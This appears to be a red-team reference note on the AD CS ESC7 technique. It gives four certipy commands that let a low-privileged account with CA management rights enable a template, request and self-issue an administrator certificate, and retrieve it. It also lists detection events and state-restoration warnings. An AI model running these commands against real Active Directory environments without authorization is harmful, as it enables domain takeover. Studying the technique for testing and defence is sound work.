---
note_id: AD-4C-17
title: "AD CS ESC7 (CA management rights)"
type: technique
phase: privesc
mitre: [T1649]
impact_tier: standard
state_modifying: true
tools: [certipy, certify]
canvas_node_id: 54c8723ab830
tags: [active-directory, technique, phase/privesc, mitre/T1649, state-modifying]
---

# AD CS ESC7 (CA management rights)

> [!warning] Operational Safety (State-Modifying)
> This technique modifies Active Directory state (ACLs, attributes, objects, or templates). Snapshot or record the original state before execution and restore it immediately after verification.

**MITRE:** `T1649`  |  **Phase:** `privesc`  |  **Tools:** `certipy`, `certify`
> **Detection:** Review CA Manage CA/Manage Certificates assignments and audit administrative, approval and issuance-state changes.

---

### Affected object / attribute
**CA object roles** — **Manage CA** / **Manage Certificates**.

### Concept (deep)
A low-priv principal holds a CA management role → approve own pending requests or issue arbitrary certificates. With **Manage CA**, enable the ESC6 flag and chain.

### Commands
```bash
# ── Enable a template (Manage CA) ───────────────────────────────────
certipy ca -u lowpriv@corp.local -p 'Password123!' \
  -ca CORP-CA -enable-template Vuln

# ── Request a pending certificate ────────────────────────────────────
certipy req -u lowpriv@corp.local -p 'Password123!' \
  -ca CORP-CA -template Vuln -upn administrator@corp.local

# ── Issue the pending request ────────────────────────────────────────
certipy ca -u lowpriv@corp.local -p 'Password123!' \
  -ca CORP-CA -issue-request <id>

# ── Retrieve the certificate ─────────────────────────────────────────
certipy req -u lowpriv@corp.local -p 'Password123!' \
  -ca CORP-CA -retrieve <id>
```

### Detection
**4887** (cert issued) by a non-CA-officer; CA role changes. `Manage CA` should be **EA-only**.

---

## Connections
- **Parent MOC:** [[04c - AD CS Exploitation Pipeline]]
- **Downstream / Next Steps:** [[AD CS ESC6 (CA-wide SAN policy)]] *(enable CA SAN)*
- **Related Concepts:** [[AD CS ESC5 (PKI object permissions)]], [[AD CS ESC6 (CA-wide SAN policy)]], [[Golden certificate (CA key theft)]]
- **Tools Used:** [[Certipy]], [[Certify]]
- **Visual Map:** [[AD.canvas]]
